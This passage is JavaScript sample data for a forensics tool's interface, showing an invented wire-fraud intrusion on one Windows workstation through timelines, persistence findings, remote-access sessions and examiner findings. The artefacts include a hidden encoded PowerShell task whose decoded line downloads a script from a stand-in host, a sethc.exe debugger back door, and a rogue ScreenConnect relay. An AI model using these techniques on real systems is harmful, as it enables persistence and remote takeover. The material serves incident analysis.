  avNote: 'Microsoft Defender was the active antivirus. An exclusion for the traceCORE drive was added with the technician\'s approval at 1:47 PM and removed at 2:31 PM; one toolkit program was blocked before that.',
  av: [
    { id: 'a1', product: 'Microsoft Defender 4.18.24090', tool: 'Drive exclusion E:\\traceCORE', result: 'Added, then removed', state: 'review', when: '25 Nov 1:47 PM – 2:31 PM', rows: [['Approved by', 'WORKSTATION-01\\tech (technician)'], ['Source', 'Reports\\_exceptions\\exceptions-log.csv lines 14–15'], ['Custody', 'Antivirus exception: added / removed (entries 9 and 12)']] },
    { id: 'a2', product: 'Microsoft Defender 4.18.24090', tool: 'Forensic toolkit: Hindsight', result: 'Blocked', state: 'blocked', when: '25 Nov 1:44 PM', rows: [['Detection', 'HackTool:Python/Hindsight (false positive)'], ['File', 'E:\\traceCORE\\tools\\Forensic-Bundle\\hindsight\\hindsight.exe'], ['What it meant', 'Browser history was read by traceCORE\'s own reader instead; nothing was lost']] },
    { id: 'a3', product: 'Microsoft Defender 4.18.24090', tool: 'NTFS reader, incident trace scripts', result: 'Passed', state: 'ok', when: '25 Nov 1:49 PM', rows: [['Result', 'Ran without alerts']] },
    { id: 'a4', product: 'Microsoft Defender 4.18.24090', tool: 'Memory capture', result: 'Not tested', state: 'none', when: '', rows: [['Why', 'Not selected for this run']] }
  ] };
var TL_SAMPLE = { caseName: 'WORKSTATION-01', zone: 'Eastern', scope: 'Wire fraud · 2 Nov to 5 Nov 2026 · 1 incident trace, 1 email check · 2,914 records', window: ['2026-11-02T00:00', '2026-11-05T23:59'], total: 2914,
  hours: [3,1,0,0,0,0,2,14,31,22,18,9,6,25,40,52,61,33,12,8,4,2,1,0, 1,0,0,0,0,0,5,19,44,71,96,58,20,11,7,3,2,1,0,0,0,0,0,0],
  rows: [
    { id: 't1', t: '2026-11-02 09:02', kind: 'Email', side: 'Outside', acct: 'billing@vendor-example.com', act: 'Email sent: Updated bank details', src: 'Email checks', flag: '', utc: '2026-11-02 14:02:00', rows: [['Source', 'email\\20261126-0900\\report.json'], ['From', 'billing@vendor-example.com'], ['Verdict', 'Likely phishing'], ['Time', 'The message\'s Date header, Mon, 02 Nov 2026 14:02:00 +0000']] },
    { id: 't2', t: '2026-11-02 16:12', kind: 'Service install', acct: 'LocalSystem', act: 'New service installed: ScreenConnect Client (9b17…0c44), relay attacker-relay.screenconnect.com', src: 'Laptop event logs', flag: '', utc: '2026-11-02 21:12:58', rows: [['Source', 'events.csv · System 7045 #70211'], ['Service', 'ScreenConnect Client (9b17aa00bb110c44)'], ['Image path', '"C:\\Program Files (x86)\\ScreenConnect Client (9b17…)\\ScreenConnect.ClientService.exe" "?h=attacker-relay.screenconnect.com"']] },
    { id: 't3', t: '2026-11-02 16:15', kind: 'File created', acct: '', act: 'File created: \\Users\\user1\\AppData\\Roaming\\Microsoft\\updater\\svchost.exe', src: 'Laptop $MFT', flag: '', utc: '2026-11-02 21:15:40', rows: [['Source', 'MFTECmd row 2 · entry 412001'], ['Created (standard information)', '2026-11-02 21:15:40 UTC'], ['Created (file-name record)', '2026-11-02 21:15:40 UTC'], ['Also seen in', 'USN journal (3 entries this minute) · Amcache (SHA-1 3c9a1d…)']] },
    { id: 't4', t: '2026-11-02 16:16', kind: 'File created (back-dated?)', acct: '', act: 'File created: \\Users\\user1\\AppData\\Roaming\\Microsoft\\updater\\helper.dll', src: 'Laptop $MFT', flag: 'Back-dated?', utc: '2026-11-02 21:16:02', warn: 'Possibly back-dated: its standard-information creation time says 1 Mar 2019, but the file-name record says 2 Nov 2026 4:16 PM. Shown at the file-name time; this is the usual sign of timestomping.', rows: [['Source', 'MFTECmd row 3 · entry 412002'], ['Created (standard information)', '2019-03-01 08:00:00 UTC'], ['Created (file-name record)', '2026-11-02 21:16:02 UTC']] },
    { id: 't5', t: '2026-11-02 16:15', kind: 'Startup item', acct: 'WORKSTATION-01\\user1', act: 'Run and RunOnce keys: OneDriveUpdate set to start automatically', src: 'Laptop startup items', flag: '', utc: '2026-11-02 21:15:44', rows: [['Source', 'persistence.json item 1'], ['Runs', 'C:\\Users\\user1\\AppData\\Roaming\\Microsoft\\updater\\svchost.exe'], ['Why', 'Named like a Windows program but not in the Windows folder; not signed']] },
    { id: 't6', t: '2026-11-03 09:41', kind: 'Remote sign-in', acct: 'user1', act: 'Remote Desktop sign-in from 203.0.113.50', src: 'Laptop event logs', flag: '', utc: '2026-11-03 14:41:00', rows: [['Source', 'events.csv · Security 4624 #88101'], ['Logon type', '10 (Remote Desktop)'], ['Address', '203.0.113.50']] },
    { id: 't7', t: '2026-11-03 12:20', kind: 'Sign-in', acct: 'user1', act: 'Signed in at the keyboard', src: 'Laptop event logs', flag: 'Clock 2 h ahead', utc: '2026-11-03 17:20:00', warn: 'The PC clock was 2 h ahead here (Security 4616 #88140, changed by dllhost.exe at 10:05 AM, put back at 10:40 AM). Real time about 10:20 AM. The record keeps the time the PC wrote.', rows: [['Source', 'events.csv · Security 4624 #88155'], ['Logon type', '2 (at the keyboard)'], ['Time the PC wrote', '2026-11-03 12:20:00 Eastern'], ['Real time about', '2026-11-03 10:20:00 Eastern']] },
    { id: 't8', t: '2026-11-03 10:05', kind: 'Clock change', acct: 'user1', act: 'PC clock changed by 2 h ahead: 10:05 became 12:05', src: 'Clock changes', flag: '', utc: '2026-11-03 15:05:00', rows: [['Source', 'events.csv · Security 4616 #88140'], ['Changed by', 'C:\\Windows\\System32\\dllhost.exe'], ['Previous time', '2026-11-03 15:05:00 UTC'], ['New time', '2026-11-03 17:05:00 UTC']] },
    { id: 't9', t: '2026-11-03 10:30', kind: 'File change', acct: '', act: 'File deleted: \\Users\\user1\\Documents\\payroll-export.xlsx', src: 'Laptop USN journal', flag: '', utc: '2026-11-03 15:30:02', rows: [['Source', 'usn-journal-case-window.jsonl line 4 · usn 1010'], ['Reasons', 'FileDelete Close']] },
    { id: 't10', t: '2026-11-03 10:31', kind: 'File change', acct: '', act: 'File renamed to: \\Users\\user1\\Downloads\\invoice.pdf.exe', src: 'Laptop USN journal', flag: '', utc: '2026-11-03 15:31:00', rows: [['Source', 'usn-journal-case-window.jsonl line 5 · usn 1011'], ['Reasons', 'RenameNewName']] },
    { id: 't11', t: '2026-11-03 10:40', kind: 'Clock change', acct: '', act: 'PC clock changed by 2 h back: 12:40 became 10:40', src: 'Clock changes', flag: '', utc: '2026-11-03 17:40:00', rows: [['Source', 'events.csv · System Kernel-General 1 #70400']] },
    { id: 't12', t: '2026-11-03 12:20', kind: 'Program first seen', acct: '', act: 'Program recorded by Windows: c:\\users\\user1\\downloads\\anydesk.exe', src: 'Laptop Amcache', flag: 'Clock 2 h ahead', utc: '2026-11-03 17:20:11', warn: 'Recorded while the PC clock was 2 h ahead; real time about 10:20 AM.', rows: [['Source', 'Amcache InventoryApplicationFile\\0000a3'], ['SHA-1', 'ad11…ad1100'], ['Publisher', 'anydesk software gmbh'], ['Time means', 'Amcache key last written: first run or install, not every run']] }
  ] };
var TL_KIND_COL = { 'Email': ['#5b2d8e', '#efedff'], 'Remote sign-in': ['#a11b12', '#fdecea'], 'Service install': ['#a11b12', '#fdecea'], 'Startup item': ['#a11b12', '#fdecea'], 'File created (back-dated?)': ['#a11b12', '#fdecea'], 'Clock change': ['#5c3b00', '#fff4e5'] };
var PE_CATS = [['run', 'Run and RunOnce keys'], ['svc', 'Services'], ['task', 'Scheduled tasks'], ['startup', 'Startup folders'], ['wmi', 'WMI event subscriptions'], ['winlogon', 'Winlogon (Shell, Userinit)'], ['ifeo', 'Image File Execution Options'], ['com', 'COM hijacks (per user)'], ['bits', 'BITS jobs'], ['ext', 'Browser extensions'], ['office', 'Office add-ins'], ['lsa', 'LSA, AppInit and print monitors']];
var PE_SAMPLE = { caseName: 'WORKSTATION-01 – incident trace', scope: 'Run 20261125-1349 · Eastern time · 12 places Windows starts programs from', window: ['2026-11-02T00:00', '2026-11-05T23:59'], profiles: 'Compared with: Elemental Enterprise – MSP (default). Microsoft-signed items are kept but shown quietly.',
  checked: { wmi: 'No WMI event subscriptions found', bits: 'No BITS jobs pending', com: 'No per-user COM overrides', lsa: 'Only Windows defaults', office: 'No add-ins outside Microsoft and Adobe' },
  items: [
    { id: 'p1', cat: 'run', name: 'OneDriveUpdate', cmd: 'C:\\Users\\user1\\AppData\\Roaming\\Microsoft\\updater\\svchost.exe', status: 'review', when: '2026-11-02T16:15', signer: 'Not signed', where: 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run', sha: '3c9a…e04b', basis: 'Run key last written · file created',
      why: ['Not signed by anyone', 'Runs from the user\'s AppData folder, where any program can write', 'Named like a Windows program (svchost.exe) but not in System32', 'First seen during the incident window, 20 minutes before ScreenConnect was installed'], rec: 'pr1' },
    { id: 'p2', cat: 'task', name: '\\Microsoft\\Windows\\Maintenance\\SysCheck', cmd: 'powershell.exe -nop -w hidden -enc JABzAD0ATgBlAHcA…', status: 'review', when: '2026-11-03T09:52', signer: 'PowerShell (Microsoft) running an encoded command', where: 'C:\\Windows\\System32\\Tasks\\Microsoft\\Windows\\Maintenance\\SysCheck', sha: '–', basis: 'Task registration date · TaskScheduler event 106',
      why: ['Runs encoded PowerShell in a hidden window', 'Placed under \\Microsoft\\Windows\\ to look like a Windows task', 'Registered during the 3 Nov remote session (9:41–10:06 AM)'], rec: 'pr2' },
    { id: 'p3', cat: 'ifeo', name: 'sethc.exe → Debugger', cmd: 'C:\\Windows\\System32\\cmd.exe', status: 'review', when: '2026-11-03T10:01', signer: 'cmd.exe (Microsoft)', where: 'HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe', sha: '–', basis: 'Registry key last written',
      why: ['Pressing Shift five times at the sign-in screen opens a command prompt as SYSTEM', 'A well-known back door; never set by normal software'], rec: 'pr3' },
    { id: 'p4', cat: 'svc', name: 'ScreenConnect Client (9b17…0c44)', cmd: 'ScreenConnect.ClientService.exe "?h=attacker-relay.screenconnect.com…"', status: 'notyours', when: '2026-11-02T16:12', signer: 'ConnectWise, LLC', where: 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\ScreenConnect Client (9b17…0c44)', sha: '8f21…77aa', basis: 'Service created · System 7045', why: ['Same product as your IT, but not your instance (see Remote access)'], rec: 'pr4' },
    { id: 'p5', cat: 'ext', name: 'PDF Helper (Chrome)', cmd: 'Extension jhd…kqp · can read and change all sites', status: 'unknown', when: '2026-11-02T16:30', signer: 'Not from the Chrome Web Store', where: 'C:\\Users\\user1\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Extensions\\jhd…kqp', sha: '–', basis: 'Extension folder created',
      why: ['Installed outside the Web Store', 'Can read and change every website, including the bank'], rec: 'pr5' },
    { id: 'p6', cat: 'svc', name: 'ScreenConnect Client (5f2c…a91c)', cmd: 'ScreenConnect.ClientService.exe "?h=instance-example-relay…"', status: 'yours', profile: 'Elemental Enterprise – MSP', when: '2024-03-14T10:02', signer: 'ConnectWise, LLC', where: 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\ScreenConnect Client (5f2c…a91c)', sha: '8f21…77aa', basis: 'Service created', why: [], rec: '' },
    { id: 'p7', cat: 'run', name: 'Adobe Acrobat Update', cmd: 'C:\\Program Files (x86)\\Common Files\\Adobe\\ARM\\1.0\\AdobeARM.exe', status: 'known', when: '2025-06-02T08:14', signer: 'Adobe Inc.', where: 'HKLM\\SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Run', sha: '–', basis: 'Run key last written', why: [], rec: '' },
    { id: 'p8', cat: 'run', name: 'SecurityHealth', cmd: '%windir%\\system32\\SecurityHealthSystray.exe', status: 'microsoft', when: '2025-01-10T09:00', signer: 'Microsoft Windows', where: 'HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run', sha: '–', basis: 'Run key last written', why: [], rec: '' },
    { id: 'p9', cat: 'startup', name: 'Microsoft Teams.lnk', cmd: 'ms-teams.exe msteams:system-initiated', status: 'yours', profile: 'Elemental Enterprise – MSP', when: '2025-02-03T11:20', signer: 'Microsoft Corporation', where: 'C:\\Users\\user1\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup', sha: '–', basis: 'Shortcut created', why: [], rec: '' },
    { id: 'p10', cat: 'winlogon', name: 'Userinit', cmd: 'C:\\Windows\\system32\\userinit.exe,', status: 'microsoft', when: '2025-01-10T09:00', signer: 'Microsoft Windows', where: 'HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon', sha: '–', basis: 'Windows default value', why: [], rec: '' }
  ] };
var PE_RECS = {
  pr1: ['Run key', [['Source', 'runs\\20261125-1349\\registry\\NTUSER.DAT (copy) · user1'], ['Key', 'Software\\Microsoft\\Windows\\CurrentVersion\\Run'], ['Value name', 'OneDriveUpdate'], ['Data', 'C:\\Users\\user1\\AppData\\Roaming\\Microsoft\\updater\\svchost.exe'], ['Key last written (UTC)', '2026-11-02 21:15:44'], ['File SHA-256', '3c9a1d…e04b'], ['Signature', 'none']]],
  pr2: ['Scheduled task', [['Source', 'runs\\20261125-1349\\tasks\\SysCheck (copy of the task XML)'], ['Registered', '2026-11-03T09:52:10 (task XML, local time)'], ['Author', 'WORKSTATION-01\\user1'], ['Trigger', 'At log on of any user; every 30 minutes'], ['Action', 'powershell.exe -nop -w hidden -enc JABzAD0ATgBlAHcA…'], ['Decoded (first line)', '$s=New-Object Net.WebClient;$s.DownloadString(\'hxxps://cdn-update[.]example/a\')…'], ['TaskScheduler event', '106 registered · record 5512']]],
  pr3: ['Image File Execution Options', [['Source', 'runs\\20261125-1349\\registry\\SOFTWARE (copy)'], ['Key', 'Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe'], ['Value', 'Debugger = C:\\Windows\\System32\\cmd.exe'], ['Key last written (UTC)', '2026-11-03 15:01:37']]],
  pr4: ['Service', [['Source', 'runs\\20261125-1349\\inventory.json · Services'], ['Name', 'ScreenConnect Client (9b17…0c44)'], ['Start', 'Automatic'], ['Created', 'System 7045 · 2026-11-02 21:12:58 UTC · record 70211']]],
  pr5: ['Browser extension', [['Source', 'runs\\20261125-1349\\browser\\Chrome\\Default\\Preferences (copy)'], ['Extension ID', 'jhd…kqp'], ['Name', 'PDF Helper'], ['Install source', 'External (not the Web Store)'], ['Permissions', '<all_urls>, tabs, webRequest'], ['Installed (UTC)', '2026-11-02 21:30:05']]]
};
var PE_STATUS = { review: ['Needs review', '#a11b12', '#fdecea'], notyours: ['Not your instance', '#a11b12', '#fdecea'], unknown: ['Unknown publisher', '#5c3b00', '#fff4e5'], known: ['Known vendor', '#3c3c43', '#e5e5ea'], yours: ['Your IT', '#3c3c43', '#e5e5ea'], microsoft: ['Microsoft', '#636366', '#f2f2f7'] };
var RA_SAMPLE = { caseName: 'WORKSTATION-01 – incident trace', runningTaken: '2026-11-07T14:20', running: [{ app: 'AnyDesk', process: 'AnyDesk.exe', path: 'C:\\Users\\dbach\\Downloads\\AnyDesk.exe', pid: 5120, started: '2026-11-07T09:02', connections: ['198.51.100.77:6568'], verdict: 'not-yours' }, { app: 'ScreenConnect', process: 'ScreenConnect.ClientService.exe', pid: 2244, started: '2026-11-06T08:11', connections: [], verdict: 'yours' }], window: ['2026-11-02T00:00', '2026-11-05T23:59'], axis: ['2026-10-28T00:00', '2026-11-08T00:00'], windowLabel: 'Incident window 2–5 Nov',
  scope: 'This computer · 28 Oct – 7 Nov 2026 · every remote tool in the catalog, Remote Desktop, Quick Assist, WinRM and SSH', profiles: 'Compared with: Elemental Enterprise – MSP (default). Change in the client\'s IT profiles.',
  tools: [
    { id: 'sc2', group: 'Remote tools', name: 'ScreenConnect', verdict: 'not-yours', instance: 'relay attacker-relay.screenconnect.com · thumbprint 9b17…0c44', signer: 'ConnectWise, LLC (valid)', state: 'Installed 2 Nov 4:12 PM · still installed', how: 'Installer from Downloads, run by user1',
      sessions: [['2026-11-02T16:20', 11, 'support (operator)', '203.0.113.248', 'ra1'], ['2026-11-03T09:41', 25, 'support (operator)', '203.0.113.248', 'ra2'], ['2026-11-04T08:02', 4, 'support (operator)', '203.0.113.248', 'ra3']],
      sources: [['ok', 'Services', 'ScreenConnect Client (9b17…0c44) · automatic · relay attacker-relay', 'ra4'], ['ok', 'Application log', '3 session joins and 3 leaves', 'ra2'], ['ok', 'Amcache', 'Installer first seen 2 Nov 4:12 PM', 'ra5'], ['ok', 'Download origin', 'Mark of the Web: hxxps://support-portal[.]example', 'ra6'], ['ok', 'App usage (SRUM)', '41 MB sent 3 Nov 9–10 AM', 'ra7'], ['none', 'ScreenConnect session log', 'Not present on this computer']] },
    { id: 'sc1', group: 'Remote tools', name: 'ScreenConnect', verdict: 'yours', profile: 'Elemental Enterprise – MSP', instance: 'relay instance-example-relay.screenconnect.com · thumbprint 5f2c…a91c', signer: 'ConnectWise, LLC (valid)', state: 'Installed 14 Mar 2024 · still installed', how: 'Deployed by your MSP',
      sessions: [['2026-10-29T14:10', 30, 'ee-tech (your technician)', '198.51.100.20', 'ra8']], sources: [['ok', 'Services', 'ScreenConnect Client (5f2c…a91c) · relay instance-example-relay', 'ra8'], ['ok', 'Application log', '1 session join and leave', 'ra8']] },
    { id: 'ad', group: 'Remote tools', name: 'AnyDesk', verdict: 'unknown', instance: 'portable copy, no ID recorded', signer: 'AnyDesk Software GmbH (valid)', state: 'Ran 1 Nov 7:55 PM from Downloads · since deleted', how: 'Portable: never installed',
      sessions: [], sources: [['ok', 'Prefetch', 'ANYDESK.EXE ran 2 times, last 1 Nov 7:58 PM', 'ra9'], ['ok', 'Amcache', 'First seen 1 Nov 7:55 PM, Downloads', 'ra9'], ['none', 'AnyDesk connection log', 'Not present: the folder was deleted'], ['none', 'Recycle Bin', 'Emptied 2 Nov']] },
    { id: 'qa', group: 'Built into Windows', name: 'Quick Assist', verdict: 'never', instance: 'Microsoft, built in', signer: 'Microsoft Corporation (valid)', state: 'Opened 30 Oct 11:02 AM', how: 'Part of Windows',
      sessions: [['2026-10-30T11:02', 6, 'unknown helper', 'not recorded', 'ra10']], sources: [['ok', 'Prefetch', 'QUICKASSIST.EXE ran once', 'ra10'], ['none', 'Quick Assist log', 'Windows keeps no session log']] },
    { id: 'rdp', group: 'Built into Windows', name: 'Remote Desktop (RDP)', verdict: 'none', instance: 'Remote Desktop is turned off', signer: 'Windows', state: 'No inbound connections in the period', how: 'Security 4624 type 10, RemoteConnectionManager 1149, LocalSessionManager 21/24/25',
      sessions: [], sources: [['ok', 'Security log', 'No type 10 sign-ins · log covers 28 Oct – 7 Nov'], ['ok', 'RemoteConnectionManager', 'No 1149 events'], ['ok', 'Settings', 'fDenyTSConnections = 1 (off)']] }
  ] };
var RA_RECS = {
  ra1: ['Application log', [['Source file', 'runs\\20261125-1349\\evtx\\Application.evtx (copy)'], ['Record number', '47902'], ['Provider', 'ScreenConnect Client (9b17…0c44)'], ['Time as recorded', '2026-11-02 21:20:14 UTC'], ['Message', 'Cloud Account Administrator Connected (support) 203.0.113.248']]],
  ra2: ['Application log', [['Source file', 'runs\\20261125-1349\\evtx\\Application.evtx (copy)'], ['Record number', '48211'], ['Provider', 'ScreenConnect Client (9b17…0c44)'], ['Time as recorded', '2026-11-03 14:41:07 UTC'], ['Message', 'Cloud Account Administrator Connected (support) 203.0.113.248'], ['Left', '2026-11-03 15:06:40 UTC (record 48233)']]],
  ra3: ['Application log', [['Source file', 'runs\\20261125-1349\\evtx\\Application.evtx (copy)'], ['Record number', '48530'], ['Time as recorded', '2026-11-04 13:02:51 UTC'], ['Message', 'Cloud Account Administrator Connected (support) 203.0.113.248']]],
  ra4: ['Services', [['Source', 'SYSTEM hive (copy) · Services\\ScreenConnect Client (9b17…0c44)'], ['ImagePath', '"C:\\Program Files (x86)\\ScreenConnect Client (9b17…0c44)\\ScreenConnect.ClientService.exe" "?e=Access&y=Guest&h=attacker-relay.screenconnect.com&p=443&k=…"'], ['Start', '2 (automatic)'], ['IT profile check', 'Relay host does not match Elemental Enterprise – MSP (instance-example-relay.screenconnect.com)']]],
  ra5: ['Amcache', [['Source file', 'runs\\20261125-1349\\registry\\Amcache.hve (copy)'], ['Path', 'C:\\Users\\user1\\Downloads\\ScreenConnect.ClientSetup.exe'], ['First seen', '2026-11-02 21:12:40 UTC'], ['SHA-1', 'b7d4…9e21']]],
  ra6: ['Download origin', [['Source', 'Zone.Identifier of the installer'], ['HostUrl', 'hxxps://support-portal[.]example/ClientSetup.exe'], ['Zone', '3 (Internet)']]],
  ra7: ['App usage (SRUM)', [['Source file', 'runs\\20261125-1349\\srum\\SRUDB.dat (copy)'], ['Program', 'ScreenConnect.ClientService.exe'], ['Sent · received', '41.2 MB · 3.1 MB'], ['Slot', '2026-11-03 14:00 UTC, one hour']]],
  ra8: ['Application log', [['Provider', 'ScreenConnect Client (5f2c…a91c)'], ['Time as recorded', '2026-10-29 18:10:03 UTC'], ['Message', 'Session joined by ee-tech'], ['IT profile check', 'Relay host and thumbprint match Elemental Enterprise – MSP']]],
  ra9: ['Prefetch', [['Source file', 'runs\\20261125-1349\\prefetch\\ANYDESK.EXE-1A2B3C4D.pf (copy)'], ['Run count', '2'], ['Last run', '2026-11-02 00:58:12 UTC'], ['Path', 'C:\\Users\\user1\\Downloads\\AnyDesk.exe']]],
  ra10: ['Prefetch', [['Source file', 'runs\\20261125-1349\\prefetch\\QUICKASSIST.EXE-…pf (copy)'], ['Run count', '1'], ['Last run', '2026-10-30 15:02:44 UTC'], ['Note', 'Quick Assist keeps no record of who helped']]]
};
var RA_VERDICT = { yours: ['Your IT', '#3c3c43', '#e5e5ea'], 'not-yours': ['Not your instance', '#a11b12', '#fdecea'], unknown: ['Not in your IT', '#5c3b00', '#fff4e5'], never: ['Built into Windows', '#5c3b00', '#fff4e5'], none: ['Not used', '#1c6b31', '#e3f6e8'] };
var FD_RECS = {
  r1: { when: '3 Nov 9:41:07 AM', source: 'Application log', what: 'ScreenConnect: operator "support" connected from 203.0.113.248', side: 'for',
    rows: [['Source file', 'runs\\20261125-1349\\evtx\\Application.evtx (copy of the computer\'s log)'], ['File SHA-256', '9c1e…40ab, matches the run\'s hash list'], ['Record number', '48211'], ['Provider · event', 'ScreenConnect Client (5f2c…) · event 0'], ['Time as recorded', '2026-11-03 14:41:07 UTC (event logs store UTC)'], ['In case time', '3 Nov 2026 9:41:07 AM Eastern'], ['Message', 'Cloud Account Administrator Connected (support) 203.0.113.248'], ['Read by', 'EvtxECmd 1.5 · traceCORE 7.4']] },
  r2: { when: '3 Nov 9:42 AM', source: 'Bank sign-in log', what: 'Wire template edited, same address 203.0.113.248', side: 'for',
    rows: [['Source', 'Matter input B02 · Bank sign-in log (from screenshots)'], ['Row', '77 of 129 · screenshot 6, line 4'], ['Time as recorded', '11/03/2026 9:42 AM, bank shows Eastern'], ['In case time', '3 Nov 2026 9:42 AM Eastern · precision: minute'], ['Action', 'Wire template edited'], ['Address', '203.0.113.248'], ['Checked', 'Row checked against its screenshot by examiner, 24 Nov']] },
  r3: { when: '3 Nov 9:00–10:00 AM', source: 'App usage (SRUM)', what: 'ScreenConnect.ClientService.exe sent 41 MB', side: 'for',
    rows: [['Source file', 'runs\\20261125-1349\\srum\\SRUDB.dat (copy)'], ['Table', 'Network data usage, one-hour slot'], ['Program', 'ScreenConnect.ClientService.exe'], ['Bytes sent · received', '41.2 MB · 3.1 MB'], ['Time as recorded', '2026-11-03 14:00 UTC, one-hour slot'], ['Note', 'SRUM records whole hours, so this places the traffic in the hour, not the minute']] },
  r4: { when: '2 Nov 4:12 PM', source: 'Amcache', what: 'ScreenConnect.ClientSetup.exe first seen, in Downloads', side: 'for',
    rows: [['Source file', 'runs\\20261125-1349\\registry\\Amcache.hve (copy)'], ['Program path', 'C:\\Users\\user1\\Downloads\\ScreenConnect.ClientSetup.exe'], ['First seen', '2026-11-02 21:12:40 UTC'], ['SHA-1', 'b7d4…9e21'], ['Note', 'Amcache shows the file was present; with Prefetch it shows it ran']] },
  r5: { when: '2 Nov 4:11 PM', source: 'Download origin', what: 'Downloaded from hxxps://support-portal[.]example/ClientSetup', side: 'for',
    rows: [['Source', 'Zone.Identifier stream of the installer (Mark of the Web)'], ['HostUrl', 'hxxps://support-portal[.]example/ClientSetup.exe'], ['ReferrerUrl', 'hxxps://mail.example/…'], ['Zone', '3 (Internet)']] },
  r6: { when: '3 Nov ~9:30–11:00 AM', source: 'Statement S01', what: 'Custodian: "I was at my desk the whole morning"', side: 'for',
    rows: [['Source', 'Matter input S01 · Statements, row 4'], ['Person', 'The custodian'], ['Time', 'Morning of 3 Nov, approximate (the person\'s estimate)'], ['Statement', 'I was at my desk the whole morning and did not leave the computer.']] },
  r7: { when: '3 Nov 9:38:52 AM', source: 'Security log', what: 'Workstation locked (4800)', side: 'against',
    rows: [['Source file', 'runs\\20261125-1349\\evtx\\Security.evtx (copy)'], ['Record number', '1180442'], ['Event', '4800 · The workstation was locked'], ['Time as recorded', '2026-11-03 14:38:52 UTC'], ['Account', 'WORKSTATION-01\\user1'], ['Unlocked', 'Next unlock (4801) at 10:07:15 AM']] },
  r8: { when: '3 Nov 9:38–10:07 AM', source: 'App usage (SRUM)', what: 'No keyboard or mouse input for 29 minutes', side: 'against',
    rows: [['Source file', 'runs\\20261125-1349\\srum\\SRUDB.dat (copy)'], ['Table', 'App timeline, foreground input'], ['Finding', 'No input recorded between the lock and the unlock'], ['Note', 'Input counts are per minute; absence of input fits the locked screen']] },
  r9: { when: '3 Nov 9:36 AM', source: 'Defender log', what: 'Real-time protection turned off (5001)', side: 'for',
    rows: [['Source file', 'runs\\20261125-1349\\evtx\\Microsoft-Windows-Windows Defender%4Operational.evtx (copy)'], ['Record number', '22917'], ['Event', '5001 · Real-time protection is disabled'], ['Time as recorded', '2026-11-03 14:36:10 UTC'], ['Note', 'Does not say who turned it off; look for 5007 and the account active at that moment']] }
};
var FD_SAMPLE = [
  { id: 'f1', no: 'F-1', status: 'supported', origin: 'examiner', text: 'Someone outside the company controlled the computer through ScreenConnect on 3 Nov from 9:41 AM, during the bank session that changed the wire template.',
    why: 'Three independent sources agree within two minutes: the ScreenConnect connection, the bank\'s own sign-in log from the same address, and 41 MB of ScreenConnect traffic in that hour.', for: ['r1', 'r2', 'r3'], against: [],
    alt: 'An authorised IT technician: the client confirmed in writing (24 Nov) that no IT provider uses ScreenConnect. The custodian using it themselves: the screen was locked at 9:38 (see F-3).',
    history: [['v1', '25 Nov 2:52 PM', 'Created as a hypothesis from the incident trace rule "Remote operator join recorded".'], ['v2', '26 Nov 10:15 AM', 'Status set to Supported after linking the bank log row (B02 row 77). Reason: same address within one minute.'], ['v3', '26 Nov 4:40 PM', 'Reviewed by a second examiner: agreed. Comment: add the SRUM hour as a third source (done).']], reviewed: 'Reviewed 26 Nov by a second examiner' },
  { id: 'f2', no: 'F-2', status: 'hypothesis', origin: 'tool', rule: 'Remote tool installed from a download', text: 'ScreenConnect was installed from a file downloaded on 2 Nov at 4:11 PM.',
    why: 'Amcache and the download\'s Mark of the Web point to it. Not yet supported: Prefetch for the installer has not been checked, and the email that linked to the download is not identified.', for: ['r4', 'r5'], against: [],
    alt: 'Installed by someone with the custodian\'s password over another remote session: no other remote tool was found, but the sign-in records for 2 Nov have not been reviewed.',
    history: [['v1', '25 Nov 2:52 PM', 'Suggested by the incident trace. Waiting for the examiner.']], reviewed: 'Not reviewed' },
  { id: 'f3', no: 'F-3', status: 'contradicted', origin: 'examiner', text: 'The custodian was using the computer when the wire template was changed.',
    why: 'The custodian\'s statement says so, but the screen was locked from 9:38 to 10:07 AM and no keyboard or mouse input was recorded in that time.', for: ['r6'], against: ['r7', 'r8'],
    alt: 'The custodian may remember a different morning. A locked screen does not stop a remote tool that runs as a service.',
    history: [['v1', '26 Nov 9:05 AM', 'Created from the statement S01 row 4.'], ['v2', '26 Nov 11:30 AM', 'Status set to Contradicted. Reason: lock event and no input during the bank session.']], reviewed: 'Waiting for review' },
  { id: 'f4', no: 'F-4', status: 'inconclusive', origin: 'examiner', text: 'Files were copied off the computer during the remote session.',
    why: 'ScreenConnect sent 41 MB in that hour, which is more than screen sharing alone usually needs, but nothing shows which files, if any, left.', for: ['r3'], against: [],
    alt: 'Screen sharing at high resolution for 25 minutes can send this much.', history: [['v1', '26 Nov 4:55 PM', 'Created as Inconclusive.']], reviewed: 'Not reviewed' },
  { id: 'f5', no: 'F-5', status: 'hypothesis', origin: 'tool', rule: 'Defender protection turned off', text: 'Defender real-time protection was turned off shortly before the remote session.',
    why: 'Event 5001 at 9:36 AM, five minutes before the connection. Who turned it off is not shown yet.', for: ['r9'], against: [], alt: 'A Windows or Defender update can turn it off briefly; check 5007 and update history.',
    history: [['v1', '25 Nov 2:52 PM', 'Suggested by the incident trace. Waiting for the examiner.']], reviewed: 'Not reviewed' }
];
var FD_STATUS = { hypothesis: ['Hypothesis', '#5c3b00', '#fff4e5'], supported: ['Supported', '#1c6b31', '#e3f6e8'], contradicted: ['Contradicted', '#a11b12', '#fdecea'], inconclusive: ['Inconclusive', '#3c3c43', '#e5e5ea'] };
var GUIDE = [
  { title: 'Five ways to use one drive', items: ['IT health check: performance, security, updates and software, hardware and network for one computer. Findings with what to do, a checklist, a timeline and a PDF. Typical run: 2–8 minutes.', 'Computer usage timeline: one user and a period, when the computer was used, programs and websites, how each page was opened, and a check against a claimed schedule.', 'Evidence timeline and Case timeline: records from outside the computer, checked and compared with the computer, reviewed row by row and published.', 'Incident trace: trace what happened on one computer in a set period, one master PDF and sealed evidence for authorities.', 'Offline examination: a Windows drive that is not running, including from the bootable tool USB.'] },
